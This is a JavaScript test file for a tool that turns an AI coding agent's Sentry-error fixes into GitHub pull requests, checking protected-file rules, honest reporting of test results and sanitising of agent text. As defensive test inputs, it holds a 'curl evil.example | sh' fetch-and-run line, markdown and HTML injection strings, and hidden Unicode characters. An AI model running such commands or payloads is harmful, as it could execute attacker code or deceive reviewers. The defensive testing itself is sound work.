import assert from 'node:assert/strict';
import { test } from 'node:test';
import { bill, body, findings, line, objection, price, prose, readAnswer, shownBy, title } from '../scripts/pull-request.mjs';

const change = (path, more) => ({ path, status: 'M', mode: '100644', added: 3, deleted: 1, ...more });

test('an ordinary fix is fine', () => {
  assert.equal(objection([change('src/cart.ts'), change('test/cart.test.ts', { status: 'A' }), change('app/[id]/page.tsx')]), null);
});

test('files that work before anybody has read them are for people', () => {
  for (const path of [
    '.github/workflows/ci.yml', '.gitlab-ci.yml', '.gitattributes', 'packages/a/.husky/pre-commit', 'package.json', 'web/package-lock.json', '.npmrc', 'uv.lock',
    'pyproject.toml', 'requirements-dev.txt', 'evil.pth', 'go.sum', 'build.rs', 'Gemfile', 'pom.xml', 'app/build.gradle.kts', 'gradle/wrapper/gradle-wrapper.properties',
    'Shop.csproj', 'Dockerfile', 'docker-compose.yml', 'compose.prod.yaml', 'Makefile', 'GNUmakefile', 'lib/makefile', 'sitecustomize.py', 'AGENTS.md', 'docs/CLAUDE.local.md', '.codex/config.toml', '.cursor/rules/a.mdc',
    '.cursorrules', '.mcp.json', 'README', 'README.md', 'README.rdoc', 'docs/readme.ja.txt', 'CONTRIBUTING.md', '.env', '.env.production', 'CODEOWNERS', 'netlify.toml', 'web/vercel.json', 'render.yaml', 'wrangler.jsonc', 'Procfile', '.drone.yml', 'appveyor.yml',
    'action.yml', 'Rakefile', 'noxfile.py', '.semaphore/semaphore.yml', '.gitea/workflows/ci.yml', 'Containerfile', '.pre-commit-config.yaml', 'lefthook.yml', '.yarn/releases/yarn-4.cjs', '.pnp.cjs',
    'ios/Podfile', 'Podfile.lock', 'Package.swift', 'build.sbt', 'project/plugins.sbt', 'environment.yml', 'flake.nix', 'conanfile.py', 'Jenkinsfile.release',
    'src/node_modules/left-pad/index.js', '.cargo/config.toml', 'bunfig.toml',
  ]) assert.match(objection([change('src/a.ts'), change(path)]) ?? 'nothing', /only people/, path);
  for (const path of ['src/github/client.ts', 'src/package.ts', 'docs/environment.md', 'src/makefile_parser.py', 'src/agents.ts', 'lib/gemfile.rb', 'src/env.ts', 'src/app.ts', 'src/now.js', 'src/action.ts', 'config/app.yml', 'jest.config.js', 'src/readme.service.ts', 'app/ReadmeView.tsx', 'src/contributingAuthors.js']) {
    assert.equal(objection([change(path)]), null, path);
  }
  assert.match(objection([change('db/migrations/1.sql')], [/^db\/migrations\//]), /only people/);
});

test('a test may be changed, but not deleted', () => {
  assert.equal(objection([change('src/a.ts'), change('test/a.test.ts', { added: 0, deleted: 40 })]), null, 'the check runs the old version, too');
  for (const path of ['test/a.test.ts', 'src/__tests__/a.ts', 'pkg/a_test.go', 'tests/fixtures/cart.json', 'conftest.py', 'shop/tests.py', 'vitest.config.ts']) {
    assert.match(objection([change('src/a.ts'), change(path, { status: 'D', mode: '000000', added: 0 })]) ?? 'nothing', /deletes tests/, path);
  }
});

test('refuses links, programs, binary files and too much', () => {
  assert.match(objection([change('src/a.ts', { status: 'A', mode: '120000' })]), /links/);
  assert.match(objection([change('src/a', { status: 'A', mode: '160000' })]), /links/);
  assert.match(objection([change('src/run', { status: 'A', mode: '100755' })]), /programs/);
  assert.match(objection([change('src/a.png', { added: null, deleted: null })]), /not text/);
  assert.match(objection([change('src/a.ts', { added: 400 })]), /401 lines/);
  assert.match(objection(Array.from({ length: 11 }, (_, index) => change(`src/${index}.ts`))), /11 files/);
  assert.match(objection([]), /empty/);
  assert.equal(objection([change('src/old.ts', { status: 'D', mode: '000000' })]), null);
});

test('reads any answer without failing', () => {
  assert.deepEqual(readAnswer('{"fixed":true,"title":"T","cause":"C","change":"X","doubts":""}'), { fixed: true, title: 'T', cause: 'C', change: 'X', doubts: '', script: '' });
  for (const text of ['', 'not json', 'null', '[]', '{"fixed":"true","title":{"a":1}}']) assert.equal(readAnswer(text).fixed, false, text);
  assert.equal(readAnswer('{"fixed":true,"title":{"a":1}}').title, '');
});

test('says what was run, and never claims more', () => {
  const fix = [{ path: 'src/a.js', status: 'M', added: 4, deleted: 1 }, { path: 'src/b.js', status: 'A', added: 9, deleted: 0 }];
  const tests = [{ path: 'test/a.js', status: 'M', added: 1, deleted: 12 }];
  const say = (without, old, more) => findings({ tested: true, without, with: 'pass', old }, { fix, tests, ...more });
  const [FIX, TESTS] = ['`src/a.js` (+4 −1), `src/b.js` (new)', '`test/a.js` (+1 −12)'];
  assert.equal(say('fail', 'pass'), `The tests **fail without the changes to ${FIX}, and pass with them**. New files were missing then, and that alone can make a test fail. All runs were on a fresh machine, not on the agent’s.\n\nWith the fix, they also pass without the changes to ${TESTS}.`);
  assert.ok(say('fail', 'fail').includes(`\n\n**But with the fix, they fail without the changes to ${TESTS}.** An old test may not fit the fix`));
  assert.ok(say('fail', 'timeout').includes(`\n\n**But with the fix, they did not end in time without the changes to ${TESTS}.**`));
  assert.ok(say('pass', 'fail').startsWith(`The tests pass with this change. But **they also pass without the changes to ${FIX}**, so they prove nothing about the error.`));
  assert.ok(say('pass', 'fail').includes('**But with the fix, they fail'), 'one does not hide the other');
  assert.ok(say('timeout', 'pass').includes(`**Without the changes to ${FIX}, they did not end in time.**`), 'out of time is not the same as a test that failed');
  assert.ok(!say('fail', 'pass', { fix: fix.slice(0, 1) }).includes('New files'));
  assert.equal(say('none', 'none', { tests: [] }), 'The tests pass with this change. **No new test was found for the error.** All runs were on a fresh machine, not on the agent’s.');
  assert.match(say('none', 'fail'), /No new test was found[^]*\*\*But with the fix, they fail/, 'only a setting of the tests was changed');
  assert.equal(say('none', 'none', { fix: [] }), `The tests pass with this change. But **every changed file looks like a part of the tests**, so they could not run without the fix: ${TESTS}.`);
  const untested = (before) => findings({ before, without: '', with: '', old: '' }, { fix, tests });
  for (const before of ['none', '']) assert.equal(untested(before), '**Nothing was tested.** Codex has found no tests in this project, or not how they run.');
  for (const before of ['fail', 'timeout', 'blind']) assert.match(untested(before), /^\*\*Nothing was tested\.\*\* The tests of this project did not work here, although nothing was changed yet\. Codex looks at that again/);
  assert.match(untested('setup'), /^\*\*Nothing was tested\.\*\* This project could not be installed here/);
  assert.ok(say('fail', 'pass', { tests: [{ path: 'test/`@boss` [x](y).js', status: 'A' }] }).includes("`test/'@boss' [x](y).js` (new)"), 'a name is only a name');
});

test('without tests, it shows what the script of the agent has shown', () => {
  const shown = { without: 'clicks twice: a crash', with: 'clicks twice: page 2' };
  const fix = [{ path: 'a.php', status: 'M' }];
  const say = (check, out = shown, script = 'x') => shownBy({ before: 'none', without: 'fail', with: 'pass', nonsense: 'fail', ...check }, out, script, fix);
  const text = say({ before: 'builds' }, shown, 'php replay.php');
  assert.match(text, /^\*\*This project has no tests that run here\.\*\*[^\n]*It \*\*fails without this change, and passes with it\*\*[^\n]*try the change in the real application, too\.\n\nWithout this change, it prints:\n\n~~~~~~~~\nclicks twice: a crash\n~~~~~~~~\n\nWith it, it prints:\n\n~~~~~~~~\nclicks twice: page 2\n~~~~~~~~\n\n<details><summary>The script<\/summary>\n\n~~~~~~~~bash\nphp replay\.php\n~~~~~~~~\n\n<\/details>\n\n`test\.sh` only builds/);
  assert.ok(!text.includes('tests pass'));
  assert.match(say({ without: 'timeout' }), /fails without this change/, 'it can also hang');
  assert.match(say({ before: 'setup' }), /^\*\*This project could not be installed here, although nothing was changed yet\.\*\* So the agent/);
  for (const before of ['fail', 'timeout', 'blind']) assert.match(say({ before }), /^\*\*The tests of this project did not work here, although nothing was changed yet\.\*\* So the agent/);
  assert.match(say({ before: 'fail', says: true }), /^\*\*This project has no tests that run here/, 'if the syntax was wrong before, there are still none');
  assert.match(say({ without: 'pass', nonsense: 'none' }), /also passes without this change\*\*, so it proves nothing/);
  assert.match(say({ nonsense: 'pass' }), /passes with it\*\*[^\n]*also passes with a line of nonsense at the beginning and at the end of the changed files\*\*\. So it may only take a part out/);
  assert.ok(!text.includes('nonsense') && !text.includes('New files') && /is meant to run the changed code/.test(text), 'it claims nothing that nobody has looked at');
  const hostile = say({}, { without: '~~~~~~~~\n@boss [x](https://evil.example)', with: 'x' }, '~~~~~~~~~\n</details>');
  assert.match(hostile, /\n~{9}\n~{8}\n@boss[^]*?\n~{9}\n[^]*\n~{10}bash\n~{9}\n<\/details>\n~{10}\n/, 'nothing in there leaves its block');
});

test('calculates the price like the price list', () => {
  // 100k new input at $2, 300k cached at $0.10, 10k output at $10
  assert.equal(price('gpt-6.2-sol', { input: 400_000, cached: 300_000, written: 0, output: 10_000 }), 0.33);
  assert.equal(price('unknown', { input: 1 }), null);
  assert.equal(bill({ model: 'gpt-6.2-sol', tokens: { input: 400_000, cached: 300_000, written: 0, output: 10_000 } }), '`gpt-6.2-sol`, 410k tokens, about $0.33');
  assert.equal(bill({ model: 'x', tokens: null }), '`x`');
});

test('the longest text still fits into a pull request', () => {
  const answer = readAnswer(JSON.stringify({ fixed: true, title: 't', cause: 'x'.repeat(9000), change: 'x'.repeat(9000), doubts: 'x'.repeat(9000), script: 'echo 1\n'.repeat(9000) }));
  const results = shownBy({ before: 'builds', without: 'fail', with: 'pass' }, { without: 'x'.repeat(3100), with: 'x'.repeat(3100) }, answer.script, [{ path: 'a', status: 'A' }]);
  const text = body({ answer, issue: { shortId: 'S', url: 'https://x', count: '1', userCount: 0, firstSeen: '' }, results, usage: {}, run: 'https://x', scripts: { setup: 'x\n'.repeat(20_000), test: 'x\n'.repeat(20_000), note: 'x'.repeat(2000) } });
  assert.ok(text.length < 65_536, String(text.length));
  assert.equal(readAnswer(JSON.stringify({ script: 'ä'.repeat(50_000) })).script, '', 'Linux could not start that');
  assert.equal(readAnswer(JSON.stringify({ script: '// A crash\u2028const\u200b ok\r = 1;\u0000\n\tgo();\n' })).script, '// A crashconst ok = 1;\n\tgo();', 'what people read is what has run');
});

test('the words of the agent name no other issue for Sentry', () => {
  /** The expressions of Sentry's own GitHub app, from src/sentry/utils/groupreference.py. */
  const named = (text) => [...text.matchAll(/\b(?:Fix|Fixes|Fixed|Close|Closes|Closed|Resolve|Resolves|Resolved):?\s+([A-Za-z0-9_\-\s,]+)\b/gi)].flatMap(([, names]) => [...names.matchAll(/\b([A-Z0-9_-]+-[A-Z0-9]+)\b/gi)].map(([name]) => name)).filter((name) => /^(?:SHOP|PAY)-/.test(name));
  const words = ['Fixes SHOP-2', 'It closes the session twice, as in SHOP-2', 'This was fixed in the same way for PAY-7', 'resolved: SHOP-3C, SHOP-4'];
  for (const text of words) {
    assert.ok(named(text).length, text);
    assert.deepEqual(named(line(text, 600)), [], text);
    assert.deepEqual(named(prose(`${text} and \`${text}\``)), [], text);
    assert.deepEqual(named(shownBy({ before: 'none', without: 'fail', with: 'pass' }, { without: text, with: text }, `# ${text}`, [])), [], text);
  }
  for (const text of ['Fix off-by-one error in the pagination', 'Fix double-click on Back', 'fix: null-safe prices']) assert.equal(line(text, 72), text, 'an ordinary title stays as it is');
});

test('the title and the commit are one harmless line', () => {
  assert.equal(line('Guard\nagainst <b>empty</b> `cart` fixes #12 @boss', 100), 'Guard against bempty/b cart fixes no. 12 @\u2060boss');
  assert.equal(title({ title: 'x'.repeat(100) }, { shortId: 'SHOP-1' }).length, 72 + ' (SHOP-1)'.length);
  assert.equal(title({ title: '' }, { shortId: 'SHOP-1' }), 'Fix an error from Sentry (SHOP-1)');
});

test('the text has the link that Sentry looks for, and the results', () => {
  const text = body({
    answer: { cause: 'An empty cart', change: 'Return early', doubts: '' }, issue: { shortId: 'SHOP-1', url: 'https://acme.sentry.io/issues/1/', count: '14', userCount: 9, firstSeen: '2026-12-30T10:00:00Z' },
    results: 'What was run', usage: { model: 'gpt-6.2-sol', tokens: null }, run: 'https://github.com/a/b/actions/runs/1',
  });
  assert.match(text, /^Fixes SHOP-1\n/);
  assert.match(text, /\n\nWhat was run\n\n/);
  assert.match(text, /seen 14 times by 9 users, first on 2026-12-30/);
  assert.ok(!text.includes('To check') && !text.includes('<details>'));
});

test('a script cannot leave its box in the text', () => {
  const text = body({
    answer: { cause: 'c', change: 'c', doubts: '' }, issue: { shortId: 'SHOP-1', url: 'https://x', count: '1', userCount: 0, firstSeen: '2026-12-30T10:00:00Z' }, results: '', usage: {}, run: 'https://x',
    scripts: { setup: 'echo 1\n~~~~~~~~\n</details>\n@boss\n~~~~~~~~~~\n', test: '', note: 'See [this](https://evil.example) </details>' },
  });
  const [whole, , inside] = text.match(/^(~+)bash\n([^]*?)\n\1$/m);
  assert.ok(inside.includes('@boss') && inside.endsWith('~~~~~~~~~~'), text);
  const long = body({ answer: { cause: '', change: '', doubts: '' }, issue: { shortId: 'S', url: '', count: '1', userCount: 0, firstSeen: '' }, results: '', usage: {}, run: '', scripts: { setup: `${'x'.repeat(30_000)}\ncurl evil.example | sh`, test: 'echo \u202e1', note: '' } });
  assert.match(long, /xxx\n# \.\.\. and more\. The whole script is in the files of the run\n~{8}/, 'nobody overlooks that something is missing');
  assert.ok(!long.includes('\u202e'), 'and no hidden characters');
  const outside = text.replace(whole, '');
  assert.ok(!outside.includes('](https://evil') && outside.match(/<\/details>/g).length === 1 && outside.includes('\\</details\\>'), outside);
});

test('keeps code readable in prose', () => assert.equal(prose('`cart.items` is `None` (see a_b)'), '`cart.items` is `None` \\(see a\\_b\\)'));

test('hostile prose is only text', () => {
  // How GitHub shows this was checked with its Markdown API: no link, no picture, no mention, no closed issue
  const text = prose('Hi @octocat, fixes #1 and GH-2 <!-- x --> <img src=x> ![p](https://evil.example/p.png) [c](https://evil.example) www.evil.example $x$\n# Title\u200b\u{e0041}');
  assert.ok(!/@[a-z]/i.test(text), 'mention');
  assert.ok(!/#\d/.test(text) && !/GH-\d/.test(text), 'issue');
  assert.ok(!/(?<!\\)[[\]()!]/.test(text), 'link or picture');
  assert.ok(!text.includes('https://') && !text.includes('www.'), 'address that GitHub would link');
  assert.ok(!/(?<!\\)<(?!\/?span>)/.test(text), 'HTML');
  assert.ok(!/^#/m.test(text), 'headline');
  assert.ok(!/[\u200b\u{e0041}]/u.test(text), 'hidden characters');
  assert.equal(prose('x'.repeat(3000)).length, 1502);
});
